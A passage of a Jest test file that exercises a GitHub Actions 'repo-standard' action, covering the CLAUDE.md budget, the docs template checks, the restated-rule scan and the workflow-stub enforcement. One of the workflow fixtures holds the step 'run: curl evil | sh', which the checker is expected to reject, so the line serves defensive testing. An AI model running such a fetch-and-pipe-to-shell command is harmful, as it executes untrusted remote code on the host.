/**
 * @jest-environment node
 *
 * `.github/actions/repo-standard` — the CLAUDE.md budget (ops#1045, ops#1286),
 * the docs/ standard (ops#1074, ops#1088) and the restated-rules scan (#129)
 * every caller of
 * _reusable-node-ci.yml runs, and the sync that lays the fleet doc templates.
 * Each script runs here as the action runs it, `node <file>` in a checkout
 * built in tmp, so what is asserted is what it does.
 */
const {
  mkdirSync,
  mkdtempSync,
  readFileSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} = require("fs")
const { execFileSync, spawnSync } = require("child_process")
const { tmpdir } = require("os")
const { dirname, join } = require("path")
const yaml = require("js-yaml")

const ACTION = join(__dirname, "..", ".github", "actions", "repo-standard")
const action = yaml.load(readFileSync(join(ACTION, "action.yml"), "utf8"))
const stepNamed = name => action.runs.steps.find(s => s.name === name)

const tmps = []
const tmp = prefix => {
  const d = mkdtempSync(join(tmpdir(), prefix))
  tmps.push(d)
  return d
}
afterAll(() => tmps.forEach(d => rmSync(d, { recursive: true, force: true })))

/** Run one of the action's scripts in `cwd`, as its step does. */
function node(script, cwd, env, args = []) {
  const r = spawnSync("node", [join(ACTION, script), ...args], {
    cwd,
    encoding: "utf8",
    env: { ...process.env, ...env },
  })
  return { code: r.status, out: `${r.stdout}${r.stderr}` }
}

/** docs.mjs's manifest, read through Node's ESM loader. */
const MANIFEST = JSON.parse(
  execFileSync(
    "node",
    [
      "--input-type=module",
      "-e",
      `import { manifest } from ${JSON.stringify(join(ACTION, "docs.mjs"))}; console.log(JSON.stringify(manifest()))`,
    ],
    { encoding: "utf8" },
  ),
)

describe("the action", () => {
  it("is composite, and runs each check as a file of its own, nothing pasted", () => {
    expect(action.runs.using).toBe("composite")
    expect(stepNamed("Budget CLAUDE.md").run).toBe(
      'node "$GITHUB_ACTION_PATH/check-claude-md.mjs"',
    )
    expect(stepNamed("Check docs/").run).toBe(
      'node "$GITHUB_ACTION_PATH/check-docs.mjs"',
    )
    expect(stepNamed("Check restated rules").run).toBe(
      'node "$GITHUB_ACTION_PATH/check-rules.mjs"',
    )
  })

  it("passes the caller's inputs and event as env, never into the shell", () => {
    expect(stepNamed("Budget CLAUDE.md").env).toEqual({
      BUDGET: "${{ inputs.claude-md-budget }}",
    })
    expect(stepNamed("Check docs/").env).toEqual({
      EVENT: "${{ github.event_name }}",
      OWED: "${{ inputs.docs-owed }}",
    })
    expect(stepNamed("Check restated rules").env).toEqual({
      PATHS: "${{ inputs.rules-scan }}",
    })
    expect(stepNamed("Check workflows are stubs").env).toEqual({
      BESPOKE: "${{ inputs.bespoke-workflows }}",
      ENFORCE: "${{ inputs.enforce-stubs }}",
    })
    expect(stepNamed("Check workflows are stubs").run).toBe(
      'node "$GITHUB_ACTION_PATH/check-workflows.mjs"',
    )
    for (const s of action.runs.steps) expect(s.run).not.toMatch(/\$\{\{/)
  })

  it("every rule names its home and a pattern that compiles", () => {
    const rules = JSON.parse(readFileSync(join(ACTION, "rules.json"), "utf8"))
    expect(rules.length).toBeGreaterThan(0)
    for (const r of rules) {
      expect(r.home).toMatch(/^shared\/agents\/[a-z-]+\.md$/)
      expect(() => new RegExp(r.pattern, r.flags)).not.toThrow()
    }
  })
})

// ---------------------------------------------------------------------------
// #129 — every rule is stated once, in its home; a doc the caller names may
// only point at it. Rules here are rules.json's own, so a fixture states one
// by its real pattern.
// ---------------------------------------------------------------------------
// Every fleet feature is a body here, switched on by a stub and configured
// with inputs; a repo's own steps are allowed only for work unique to it,
// listed in bespoke_workflows with its reason in ops's registry.
describe("check-workflows.mjs", () => {
  const STUB = `name: CI
on:
  pull_request:
jobs:
  build:
    # a comment
    if: github.event.pull_request.draft == false
    uses: chrisgriffin/workflows/.github/workflows/_reusable-node-ci.yml@develop
    with:
      run: npm test
    secrets:
      NODE_AUTH_TOKEN: \${{ secrets.GITHUB_TOKEN }}
`
  const OWN = `name: Own
on: push
jobs:
  sync:
    runs-on: ubuntu-latest
    steps:
      - run: echo hi
`
  function repoWith(files) {
    const cwd = tmp("check-workflows-")
    mkdirSync(join(cwd, ".github", "workflows"), { recursive: true })
    for (const [name, text] of Object.entries(files))
      writeFileSync(join(cwd, ".github", "workflows", name), text)
    return cwd
  }
  const run = (files, bespoke = "") =>
    node("check-workflows.mjs", repoWith(files), {
      BESPOKE: bespoke,
      ENFORCE: "true",
    })

  it("passes a repo of stubs on this repo's bodies", () => {
    const r = run({ "ci.yml": STUB, "b.yaml": STUB })
    expect(r.code).toBe(0)
    expect(r.out).toContain("2 workflow file(s): every job a stub.")
  })

  it("fails a job with its own steps, naming the file, the job and the fix", () => {
    const r = run({ "ci.yml": STUB, "own.yml": OWN })
    expect(r.code).toBe(1)
    expect(r.out).toContain("::error file=.github/workflows/own.yml::")
    expect(r.out).toContain("job `sync` runs its own steps")
    expect(r.out).toContain("bespoke_workflows")
    expect(r.out).not.toContain("ci.yml:")
  })

  // #205: the Marketplace accepts a publish only from a job of the caller's
  // own file, so that job cannot be a call on a body.
  describe("a job of this repo's actions", () => {
    const PUBLISH = `${STUB}  publish:
    needs: build
    runs-on: ubuntu-latest
    timeout-minutes: 30
    steps:
      - name: Publish
        uses: chrisgriffin/workflows/.github/actions/vscode-publish@develop
        with:
          version: \${{ needs.build.outputs.version }}
`
    it("passes when every step is one, named or not", () => {
      expect(run({ "release.yml": PUBLISH }).code).toBe(0)
      const bare = PUBLISH.replace("- name: Publish\n        uses:", "- uses:")
      expect(bare).not.toBe(PUBLISH)
      expect(run({ "release.yml": bare }).code).toBe(0)
    })

    it("reads only `steps:` as steps, so a list under another key is not one", () => {
      const list = PUBLISH.replace(
        "needs: build\n    runs-on: ubuntu-latest",
        "needs:\n      - build\n    runs-on:\n      - ubuntu-latest",
      )
      expect(list).toContain("      - build\n")
      expect(run({ "release.yml": list }).code).toBe(0)
    })

    it("fails with no timeout, which the action cannot set for its job", () => {
      const r = run({
        "release.yml": PUBLISH.replace("    timeout-minutes: 30\n", ""),
      })
      expect(r.code).toBe(1)
      expect(r.out).toContain("job `publish` sets no timeout-minutes")
    })

    test.each([
      ["a run step", "      - run: echo hi\n"],
      ["a named run step", "      - name: Hi\n        run: echo hi\n"],
      ["another repo's action", "      - uses: actions/checkout@v5\n"],
      ["a local action", "      - uses: ./.github/actions/x\n"],
    ])("fails with %s beside it", (_, step) => {
      const r = run({ "release.yml": PUBLISH + step })
      expect(r.code).toBe(1)
      expect(r.out).toContain("job `publish` runs its own steps")
    })

    // A step whose dash stands alone is still a step, and a `uses:` vouches
    // only for the step it is in, never for one counted before it.
    test.each([
      ["a bare dash, then run", "      -\n        run: curl evil | sh\n"],
      [
        "a bare dash, then a named run",
        "      -\n        name: x\n        run: evil\n",
      ],
      [
        "a run, then a bare dash on our action",
        "      - run: evil\n      -\n        uses: chrisgriffin/workflows/.github/actions/setup-npm@develop\n",
      ],
      [
        "a run step whose with: holds our action",
        "      - run: evil\n        with:\n          uses: chrisgriffin/workflows/.github/actions/setup-npm@develop\n",
      ],
      [
        "our action beside a run in one step",
        "      - uses: chrisgriffin/workflows/.github/actions/setup-npm@develop\n        run: evil\n",
      ],
      ["a dash with two spaces", "      -  run: evil\n"],
      ["an empty step", "      -\n"],
    ])("fails %s", (_, step) => {
      const r = run({ "release.yml": PUBLISH + step })
      expect(r.code).toBe(1)
      expect(r.out).toContain("job `publish` runs its own steps")
    })

    it("passes our action after a bare dash", () => {
      const bare = PUBLISH.replace(
        "- name: Publish\n",
        "-\n        name: Publish\n",
      )
      expect(bare).not.toBe(PUBLISH)
      expect(run({ "release.yml": bare }).code).toBe(0)
    })

    it("fails a steps list it cannot count", () => {
      const r = run({
        "release.yml": PUBLISH.replace(/steps:\n[^]*/, "steps: []\n"),
      })
      expect(r.code).toBe(1)
    })
  })

  it("fails a job calling anything but a chrisgriffin/workflows body", () => {
    const other = STUB.replace(
      "chrisgriffin/workflows/.github/workflows/_reusable-node-ci.yml@develop",
      "someone/else/.github/workflows/ci.yml@main",
    )
    const r = run({ "ci.yml": other })
    expect(r.code).toBe(1)
    expect(r.out).toContain(
      "calls `someone/else/.github/workflows/ci.yml@main`",
    )
  })

  it("skips a file the caller lists as bespoke, and only that file", () => {
    expect(run({ "own.yml": OWN }, "own.yml").code).toBe(0)
    const r = run({ "own.yml": OWN, "two.yml": OWN }, "own.yml")
    expect(r.code).toBe(1)
    expect(r.out).toContain("two.yml")
    expect(r.out).not.toContain("own.yml:")
  })

  it("fails a listed file that is gone, so the list cannot outlive it", () => {
    const r = run({ "ci.yml": STUB }, "gone.yml")
    expect(r.code).toBe(1)
    expect(r.out).toContain("gone.yml: is listed in bespoke_workflows")
  })

  it("* excuses every file, for the operator itself", () => {
    expect(run({ "own.yml": OWN }, "*").code).toBe(0)
  })

  it("fails a file it cannot read by line, never passes it unread", () => {
    const r = run({ "odd.yml": OWN.replace(/^ {2}sync:/m, "    sync:") })
    expect(r.code).toBe(1)
    expect(r.out).toContain("not laid out two spaces a level")
    expect(run({ "none.yml": "name: x\non: push\n" }).code).toBe(1)
  })

  // Every caller is on @develop: an enforcing default would turn each one's
  // gate red on merge, before any had moved its workflows onto bodies.
  it("unenforced (the default), warns on every finding and passes", () => {
    for (const enforce of [undefined, "", "false"]) {
      const env = { BESPOKE: "gone.yml" }
      if (enforce !== undefined) env.ENFORCE = enforce
      const r = node("check-workflows.mjs", repoWith({ "own.yml": OWN }), env)
      expect(r.code).toBe(0)
      expect(r.out).toContain("::warning file=.github/workflows/own.yml::")
      expect(r.out).toContain("::warning file=.github/workflows/gone.yml::")
      expect(r.out).not.toContain("::error")
      expect(r.out).toContain("set enforce_stubs: true")
    }
  })

  it("passes a repo with no workflows folder", () => {
    const cwd = tmp("check-workflows-empty-")
    expect(node("check-workflows.mjs", cwd, { BESPOKE: "" }).code).toBe(0)
  })
})

describe("check-rules.mjs", () => {
  const RULES = JSON.parse(readFileSync(join(ACTION, "rules.json"), "utf8"))
  // A rule whose pattern opens with plain words, so a fixture states it
  // verbatim, and whose home doc is the home of no other rule, so a fixture
  // home need state only this one.
  const rule = RULES.find(r => r.home === "shared/agents/ai-tells.md")
  const stated = "Avoid Rhythm triplets."

  function run(paths, files = {}) {
    const dir = tmp("rules-scan-")
    for (const [f, text] of Object.entries(files)) {
      mkdirSync(dirname(join(dir, f)), { recursive: true })
      writeFileSync(join(dir, f), text)
    }
    return node("check-rules.mjs", dir, { PATHS: paths })
  }
  const home = `# Home\n\n## ${rule.section}\n\n${stated}\n`

  it("the fixtures' rule is its home's only rule", () => {
    expect(RULES.filter(r => r.home === rule.home)).toEqual([rule])
  })

  it("passes the action's own templates, so a fixed block a caller cannot edit never restates a rule", () => {
    const r = node("check-rules.mjs", ACTION, { PATHS: "templates" })
    expect(r.out).not.toContain("::error")
    expect(r.code).toBe(0)
  })

  it("holds a template's mention of Conventional Commits apart from the rule that commits are them", () => {
    const conv = RULES.find(r => r.name === "commits are Conventional Commits")
    const marker = new RegExp(conv.pattern, conv.flags)
    expect(
      marker.test("- **Commits** are Conventional Commits, one change each."),
    ).toBe(true)
    for (const restated of [
      "- Follow Conventional Commits for every commit.",
      "Commit messages are written as Conventional Commits.",
      "PR titles use Conventional Commits.",
    ])
      expect(marker.test(restated)).toBe(true)
    expect(
      marker.test("version from the Conventional Commits since the last tag"),
    ).toBe(false)
  })

  it("#197 catches a copy of the vault's read-only rule, and passes a link or a branch rule", () => {
    const vault = RULES.find(r => r.home === "shared/agents/vault.md")
    const marker = new RegExp(vault.pattern, vault.flags)
    for (const restated of [
      "## 🚫 The vault repo is READ-ONLY",
      "The vault repo is **read-only**.",
      "Never push, commit or open a PR to the vault.",
      "**Never** commit, push, or open a PR to the vault repo.",
    ])
      expect(marker.test(restated)).toBe(true)
    for (const other of [
      "- **The vault**, how to read it and what never to do there: `shared/agents/vault.md`.",
      "`vault.md` | The vault: how to read it, where to look, and that it is read-only",
      "Never push, commit or open a PR to `main` directly.",
    ])
      expect(marker.test(other)).toBe(false)
  })

  it("skips, green and saying so, when the caller names no paths", () => {
    const r = run("", { "notes/a.md": stated })
    expect(r.code).toBe(0)
    expect(r.out).toMatch(
      /No rules_scan passed; CLAUDE.md is held to the rules only if it is budgeted/,
    )
  })

  it("passes docs that only point at a rule's home", () => {
    const r = run("notes", {
      [rule.home]: home,
      "notes/a.md": `See ${rule.home}.`,
    })
    expect(r.code).toBe(0)
    expect(r.out).toMatch(/restate none of the/)
  })

  it("fails a scanned doc that restates a rule, naming the file and the home", () => {
    const r = run("notes", { "notes/deep/a.md": `Keep in mind: ${stated}` })
    expect(r.code).toBe(1)
    expect(r.out).toContain("::error file=notes/deep/a.md::")
    expect(r.out).toContain(`restates "${rule.name}"`)
    expect(r.out).toContain(rule.home)
  })

  it("matches a restatement that wraps across lines", () => {
    const wrapped = stated.replace("Rhythm ", "Rhythm\n")
    expect(wrapped).not.toBe(stated)
    expect(run("a.md", { "a.md": wrapped }).code).toBe(1)
  })

  it("scans a named file as well as a directory, and only *.md under a directory", () => {
    expect(run("CLAUDE.md", { "CLAUDE.md": stated }).code).toBe(1)
    expect(run("notes", { "notes/a.txt": stated }).code).toBe(0)
  })

  it("lets a rule's home state it, when the home is scanned too", () => {
    const r = run(rule.home, { [rule.home]: home })
    expect(r.code).toBe(0)
  })

  it("fails a home deleted or moved out of a scanned path, and not one outside every scanned path", () => {
    // Scanning the home's directory with the home gone: every rule homed
    // there has lost its one statement.
    const other = RULES.find(r => r.home !== rule.home)
    const gone = run(dirname(rule.home), { [other.home]: "x" })
    expect(gone.code).toBe(1)
    expect(gone.out).toContain(
      `::error file=${rule.home}::is gone, and it is the home of "${rule.name}"`,
    )
    // A caller that scans only its own notes has no copy of the homes.
    expect(run("notes", { "notes/a.md": "x" }).code).toBe(0)
  })

  it("passes a caller that holds no home and scans its root or an ancestor of the homes", () => {
    for (const paths of [".", "./", "shared"]) {
      const r = run(paths, { "README.md": "x", "shared/x.md": "x" })
      expect(r.out).not.toContain("is gone")
      expect(r.code).toBe(0)
    }
  })

  it("matches the home's heading as a whole line, not a substring", () => {
    for (const heading of [
      `### ${rule.section}`,
      `## ${rule.section} and more`,
    ]) {
      const r = run(rule.home, {
        [rule.home]: `# Home\n\n${heading}\n\n${stated}\n`,
      })
      expect(r.code).toBe(1)
      expect(r.out).toContain(`has no "## ${rule.section}" line`)
    }
  })

  it("skips a link in a scanned directory, dangling or looping, and still reports the rest", () => {
    const dir = tmp("rules-scan-links-")
    mkdirSync(join(dir, "notes"))
    writeFileSync(join(dir, "notes", "a.md"), stated)
    symlinkSync("gone.md", join(dir, "notes", "dangling.md"))
    symlinkSync(".", join(dir, "notes", "loop"))
    const r = node("check-rules.mjs", dir, { PATHS: "notes" })
    expect(r.code).toBe(1)
    expect(r.out).toContain("skipped notes/dangling.md: a link, not followed")
    expect(r.out).toContain("skipped notes/loop: a link, not followed")
    expect(r.out).toContain("::error file=notes/a.md::")
    expect(r.out).not.toMatch(/ENOENT|ENAMETOOLONG|at walk/)
  })

  it("fails a home in the checkout that lost its section or its rule", () => {
    const noSection = run("notes", {
      [rule.home]: `# Home\n\n${stated}\n`,
      "notes/a.md": "x",
    })
    expect(noSection.code).toBe(1)
    expect(noSection.out).toContain(`has no "## ${rule.section}"`)
    const noRule = run("notes", {
      [rule.home]: `# Home\n\n## ${rule.section}\n\nNothing here.\n`,
      "notes/a.md": "x",
    })
    expect(noRule.code).toBe(1)
    expect(noRule.out).toContain(`no longer states "${rule.name}"`)
  })

  it("never lets a home's heading state its rule: every row fails a home that keeps only the heading", () => {
    for (const r of RULES) {
      const out = node(
        "check-rules.mjs",
        (() => {
          const dir = tmp("rules-scan-heading-")
          mkdirSync(dirname(join(dir, r.home)), { recursive: true })
          writeFileSync(
            join(dir, r.home),
            `# Home\n\n## ${r.section}\n\nNothing here.\n`,
          )
          return dir
        })(),
        { PATHS: r.home },
      )
      expect(out.code).toBe(1)
      expect(out.out).toContain(`no longer states "${r.name}"`)
    }
    const vault = RULES.find(r => r.home === "shared/agents/vault.md")
    const kept = run(vault.home, {
      [vault.home]: `# Vault\n\n## ${vault.section}\n\nNever push, commit or open a PR to \`czg-vault\`.\n`,
    })
    expect(kept.out).not.toContain("::error")
    expect(kept.code).toBe(0)
  })

  it("fails a named path that is not in the checkout", () => {
    const r = run("notes gone", { "notes/a.md": "x" })
    expect(r.code).toBe(1)
    expect(r.out).toContain("rules_scan names gone")
  })

  it("reports every failure in one run", () => {
    const r = run("a.md b.md", { "a.md": stated, "b.md": stated })
    expect(r.out.match(/::error /g)).toHaveLength(2)
  })
})

// ---------------------------------------------------------------------------
// ops#1045 — the CLAUDE.md byte budget, a ratchet; ops#1286 — a CLAUDE.md
// that restates a rule whose one home is the fleet's shared docs fails too.
// ---------------------------------------------------------------------------
describe("check-claude-md.mjs", () => {
  function run(budget, claudeMd) {
    const dir = tmp("claude-md-budget-")
    if (claudeMd !== null) writeFileSync(join(dir, "CLAUDE.md"), claudeMd)
    return node("check-claude-md.mjs", dir, { BUDGET: budget })
  }

  it("passes a file inside its budget", () => {
    const r = run("2000", "# short\n")
    expect(r.code).toBe(0)
    expect(r.out).toMatch(/\/2000 bytes/)
  })

  it("fails a file over its budget, naming the size and the overage", () => {
    const r = run("2000", "x".repeat(2400) + "\n")
    expect(r.code).toBe(1)
    expect(r.out).toContain("::error")
    expect(r.out).toMatch(/2401 bytes, 401 over its 2000-byte budget/)
  })

  it("fails a line over the cap, naming the line number", () => {
    const r = run("2000", `ok\n${"x".repeat(401)}\n`)
    expect(r.code).toBe(1)
    expect(r.out).toMatch(/lines over 400 chars: 2/)
  })

  // Prettier pads table rows; a wide row is a table, not a buried rule.
  it("ignores a wide markdown table row", () => {
    expect(run("2000", `| ${"x".repeat(401)} |\n`).code).toBe(0)
  })

  // One case per distinct home, so a row pointed at the wrong file fails here.
  it.each([
    [
      "Commits are Conventional Commits.",
      "commits are Conventional Commits",
      "issue-filing.md",
    ],
    ["Never force-push.", "never force-push", "readme.md"],
    [
      "Four things block a PR and nothing else does.",
      "findings: blocking or not",
      "prompts-evaluator.md",
    ],
    [
      "Every work request starts as a spec.",
      "every work request starts as a spec",
      "build.md",
    ],
    [
      "Never set `Fable-plan-required` and `ready` in the same pass.",
      "Fable-plan-required never pairs with Ready in one pass",
      "routing.md",
    ],
    ["Avoid Rhythm triplets.", "the AI tells are listed once", "ai-tells.md"],
    [
      "- 🚫 **The vault repo is\n  READ-ONLY.**",
      "the vault repo is read-only",
      "vault.md",
    ],
  ])(
    "fails a restated fleet rule, naming the rule and its home: %s (ops#1286)",
    (line, name, home) => {
      const r = run("2000", `# Rules\n\n${line}\n`)
      expect(r.code).toBe(1)
      expect(r.out).toContain(
        `::error file=CLAUDE.md::restates "${name}", whose one home is chrisgriffin/ops shared/agents/${home}`,
      )
    },
  )

  // The two voice rows share one home; each must still fail, named and homed.
  it.each([
    ["No rah-rah positivity.", "Chris's voice is written once"],
    [
      "A rejected phrase never comes back reworded.",
      "a rejected phrase never comes back reworded",
    ],
  ])(
    "fails a restated voice rule, naming shared/agents/voice.md as its home: %s (#105)",
    (line, name) => {
      const r = run("2000", `# Rules\n\n${line}\n`)
      expect(r.code).toBe(1)
      expect(r.out).toContain(
        `::error file=CLAUDE.md::restates "${name}", whose one home is chrisgriffin/ops shared/agents/voice.md`,
      )
    },
  )

  it("skips, green and saying so, when the caller passes no budget", () => {
    const r = run("", "x".repeat(50000))
    expect(r.code).toBe(0)
    expect(r.out).toContain("No claude_md_budget passed")
  })

  it("fails a budget that is not a number", () => {
    const r = run("lots", "# short\n")
    expect(r.code).toBe(1)
    expect(r.out).toMatch(
      /claude_md_budget must be a number of bytes, got 'lots'/,
    )
  })

  it("skips a checkout with no CLAUDE.md", () => {
    expect(run("2000", null).code).toBe(0)
  })
})

// ---------------------------------------------------------------------------
// ops#1074 — the docs/ standard. Each doc the caller owes is held to the
// template under templates/: its title, its block order, its fixed blocks'
// words and everything outside a slot. The failure cases build trees from
// the manifest's shape (title, block order); the green path lays the real
// templates with sync-docs.mjs.
// ---------------------------------------------------------------------------
describe("check-docs.mjs", () => {
  const write = (dir, rel, text) => {
    mkdirSync(dirname(join(dir, rel)), { recursive: true })
    writeFileSync(join(dir, rel), text)
  }
  /** A checkout holding `files` ({ path: text }). */
  function tree(files = {}) {
    const dir = tmp("docs-standard-")
    for (const [rel, text] of Object.entries(files)) write(dir, rel, text)
    return dir
  }
  function check(dir, owed = "", extra = {}) {
    return node("check-docs.mjs", dir, { EVENT: "", OWED: owed, ...extra })
  }
  /** docs/<name>.md in the template's shape: its title, then its blocks. */
  function templated(name, fleetBody = "the template's words") {
    const t = MANIFEST[name]
    const blocks = t.blocks.map(
      ([kind, id]) =>
        `<!-- ${kind}:${id} -->\n${kind === "fleet" ? fleetBody : "Filled in."}\n<!-- /${kind}:${id} -->`,
    )
    return `${t.title}\n\n${blocks.join("\n\n")}\n`
  }
  const ADR = `---
status: proposed
date: 2026-09-22
---

# ADR-001: Do it

## Context

Why.

## Decision

What.

## Consequences

So.
`

  // #124: callers follow `develop`, so a fixed block that names a tag is
  // wrong in every repo that carries it.
  it("no template pins the shared workflows to a tag", () => {
    for (const name of ["adr-index", "architecture", "releasing", "testing"])
      expect(
        readFileSync(join(ACTION, "templates", `${name}.md`), "utf8"),
      ).not.toMatch(/\bv1\b|pinned at/)
  })

  it("the manifest names the four templates a caller may owe, each with its path, title and blocks, and no wired hook (ops#2986)", () => {
    expect(Object.keys(MANIFEST).sort()).toEqual([
      "adr-index",
      "architecture",
      "releasing",
      "testing",
    ])
    for (const name of ["adr-index", "architecture", "releasing", "testing"]) {
      const t = MANIFEST[name]
      expect(t.path).toMatch(/^docs\/.*\.md$/)
      expect(t.title).toMatch(/^# /)
      expect(t.skeleton).toMatch(/^[0-9a-f]{64}$/)
      for (const b of t.blocks) {
        expect(["fleet", "slot"]).toContain(b[0])
        if (b[0] === "fleet") expect(b[2]).toMatch(/^[0-9a-f]{64}$/)
      }
    }
  })

  it("rejects a docs_owed entry that is not a fleet template", () => {
    const r = check(tree(), "architecture roadmap")
    expect(r.code).toBe(1)
    expect(r.out).toMatch(
      /docs_owed names 'roadmap', which is not a fleet doc template/,
    )
  })

  it("refuses docs_owed: pr-form, no longer a doc a caller may owe (ops#2986)", () => {
    for (const owed of [
      "pr-form",
      "architecture pr-form",
      "pr-form  testing",
    ]) {
      const r = check(tree(), owed)
      expect(r.code).toBe(1)
      expect(r.out).toMatch(
        /::error::docs_owed names 'pr-form', which is not a fleet doc template/,
      )
      expect(r.out).not.toMatch(/TypeError/)
    }
  })

  it("passes a caller that owes nothing and has no docs/", () => {
    const r = check(tree())
    expect(r.out).not.toContain("::error")
    expect(r.code).toBe(0)
    expect(r.out).toContain("owes: nothing templated")
  })

  // Each way a doc can differ from its template, and what the check says.
  const cases = [
    [
      "a missing owed doc",
      {},
      "testing",
      "docs/testing.md",
      /missing — this repo owes docs\/testing\.md/,
    ],
    [
      "a doc whose first line is not the template title",
      { "docs/testing.md": "# Tests\n\nWords.\n" },
      "testing",
      "docs/testing.md",
      /the first line must be the template title `# Testing`/,
    ],
    [
      "a doc with the template's blocks missing",
      { "docs/testing.md": "# Testing\n\nWords.\n" },
      "testing",
      "docs/testing.md",
      /blocks are \[\], the template's are \[slot:summary fleet:gate/,
    ],
    [
      "a fixed block whose words differ from the template",
      { "docs/testing.md": templated("testing", "Someone's own words.") },
      "testing",
      "docs/testing.md",
      /fixed block fleet:gate differs from the fleet template/,
    ],
    [
      "a slot still holding its prompt",
      {
        "docs/testing.md": templated("testing").replace(
          "<!-- slot:adding -->\nFilled in.",
          "<!-- slot:adding -->\nTODO(slot): say how a test is added",
        ),
      },
      "testing",
      "docs/testing.md",
      /slot:adding is not filled/,
    ],
    [
      "an unsorted block the docs sync could not place",
      {
        "docs/testing.md":
          templated("testing") +
          "\n<!-- unsorted -->\n\nAn old paragraph.\n\n<!-- /unsorted -->\n",
      },
      "testing",
      "docs/testing.md",
      /an unsorted block/,
    ],
    [
      "a dated file under docs/",
      { "docs/report-2026-01-01.md": "# Report\n" },
      "",
      "docs/report-2026-01-01.md",
      /dated file/,
    ],
    [
      "an upper-case filename",
      { "docs/NOTES.md": "# Notes\n\nWhat it is for.\n" },
      "",
      "docs/NOTES.md",
      /lower-case/,
    ],
    [
      "a provenance line",
      {
        "docs/design.md":
          "# Design\n\nWhat it is for.\n\nMoved here in #546.\n",
      },
      "",
      "docs/design.md",
      /provenance/,
    ],
    [
      "a second title",
      { "docs/design.md": "# Design\n\nOne.\n\n# Again\n" },
      "",
      "docs/design.md",
      /exactly one/,
    ],
    [
      "a doc with no title",
      { "docs/design.md": "Just words.\n" },
      "",
      "docs/design.md",
      /opens with its one `# ` title/,
    ],
    [
      "an ADR named off the pattern",
      { "docs/adr/first-decision.md": ADR },
      "",
      "docs/adr/first-decision.md",
      /ADR-NNN-<kebab-slug>\.md/,
    ],
    [
      "an ADR with no frontmatter",
      { "docs/adr/ADR-001-do-it.md": ADR.replace(/^---[\s\S]*?---\n\n/, "") },
      "",
      "docs/adr/ADR-001-do-it.md",
      /frontmatter/,
    ],
    [
      "an ADR whose title number is not its filename's",
      { "docs/adr/ADR-001-do-it.md": ADR.replace("# ADR-001:", "# ADR-002:") },
      "",
      "docs/adr/ADR-001-do-it.md",
      /ADR-001: <title>/,
    ],
    [
      "an ADR without ## Consequences",
      {
        "docs/adr/ADR-001-do-it.md": ADR.replace(
          "## Consequences",
          "## Afterwards",
        ),
      },
      "",
      "docs/adr/ADR-001-do-it.md",
      /## Consequences/,
    ],
    [
      "a superseded ADR naming no successor",
      {
        "docs/adr/ADR-001-do-it.md": ADR.replace(
          "status: proposed",
          "status: superseded",
        ),
      },
      "",
      "docs/adr/ADR-001-do-it.md",
      /superseded-by/,
    ],
  ]

  it.each(cases)(
    "fails on %s, naming the file",
    (_, files, owed, file, why) => {
      const r = check(tree(files), owed)
      expect(r.code).toBe(1)
      const lines = r.out.split("\n").filter(l => l.includes(`file=${file}::`))
      expect(lines.length).toBeGreaterThan(0)
      expect(lines.some(l => why.test(l))).toBe(true)
    },
  )

  it("passes a filled templated doc and a well-formed ADR", () => {
    const r = check(
      tree({
        "docs/testing.md": templated("testing"),
        "docs/adr/ADR-001-do-it.md": ADR,
        "docs/design.md": "# Design\n\nIt is.\n\n```sh\n# a comment\n```\n",
      }),
    )
    // `testing` is not owed here, so its fleet block's words are not held
    // to the template's hash; everything else above is checked and passes.
    expect(r.out).not.toContain("::error")
    expect(r.code).toBe(0)
  })

  it("reports every failure in one run, not the first", () => {
    const r = check(
      tree({ "docs/a-2026-01-01.md": "# A\n", "docs/B.md": "# B\n" }),
    )
    expect(r.out.match(/::error/g)).toHaveLength(2)
  })

  // ops#1088: docs/architecture.md is living documentation. A PR that adds,
  // removes or renames a directory changes what that doc describes, so it
  // changes the doc too. Pull requests only; a caller that owes it.
  describe("the structure check (ops#1088)", () => {
    const STRUCTURE =
      /file=docs\/architecture\.md::this PR changes the directory structure/
    const git = (dir, ...args) =>
      execFileSync(
        "git",
        ["-c", "user.name=t", "-c", "user.email=t@t", ...args],
        { cwd: dir, encoding: "utf8" },
      )
    /** One base commit holding src/ and docs/architecture.md; `change` makes the PR commit. */
    function pr(
      change,
      { owed = "architecture", event = "pull_request" } = {},
    ) {
      const dir = tree({
        "src/index.js": "export {}\n",
        "docs/architecture.md": templated("architecture"),
      })
      git(dir, "init", "-q")
      git(dir, "add", "-A")
      git(dir, "commit", "-qm", "base")
      change(dir)
      git(dir, "add", "-A")
      git(dir, "commit", "-qm", "pr")
      return check(dir, owed, { EVENT: event })
    }
    const touchDoc = dir => {
      const p = join(dir, "docs/architecture.md")
      writeFileSync(
        p,
        readFileSync(p, "utf8").replace("Filled in.", "Filled in, updated."),
      )
    }

    it("names an added directory when docs/architecture.md is untouched", () => {
      const r = pr(dir => write(dir, "src/new-part/a.js", "export {}\n"))
      expect(r.out).toMatch(STRUCTURE)
      expect(r.out).toMatch(/added: src\/new-part/)
    })

    it("names a removed directory", () => {
      const r = pr(dir => rmSync(join(dir, "src"), { recursive: true }))
      expect(r.out).toMatch(/removed: src/)
    })

    it("stays quiet when docs/architecture.md changes too", () => {
      const r = pr(dir => {
        write(dir, "src/new-part/a.js", "export {}\n")
        touchDoc(dir)
      })
      expect(r.out).not.toMatch(STRUCTURE)
    })

    it("ignores test, fixture, docs, specs, public and dot directories", () => {
      const r = pr(dir => {
        write(dir, "__tests__/fixtures/x/a.json", "{}\n")
        write(dir, "test/unit/a.test.js", "\n")
        write(dir, "specs/001-x/spec.md", "# Spec\n")
        write(dir, "docs/guides/how.md", "# How\n\nIt is.\n")
        write(dir, "public/images/x/hero.png", "png\n")
        write(dir, ".vscode/settings.json", "{}\n")
      })
      expect(r.out).not.toMatch(STRUCTURE)
    })

    it("stays quiet for a PR that only edits files", () => {
      const r = pr(dir => write(dir, "src/index.js", "export const a = 1\n"))
      expect(r.out).not.toMatch(STRUCTURE)
    })

    it("does not run for a caller that does not owe architecture, or outside a pull_request", () => {
      const add = dir => write(dir, "src/new-part/a.js", "export {}\n")
      expect(pr(add, { owed: "testing" }).out).not.toMatch(STRUCTURE)
      expect(pr(add, { event: "push" }).out).not.toMatch(STRUCTURE)
    })
  })
})

// The templates and their sync have one home here, so the green path is the
// real one: a checkout laid by sync-docs.mjs, its slots filled, passes.
describe("sync-docs.mjs", () => {
  const DOCS = ["adr-index", "architecture", "releasing", "testing"]
  const fill = (dir, docs = DOCS) => {
    for (const doc of docs) {
      const p = join(dir, MANIFEST[doc].path)
      writeFileSync(
        p,
        readFileSync(p, "utf8").replace(
          /TODO\(slot\):[^\n]*/g,
          "This repo's own facts.",
        ),
      )
    }
  }

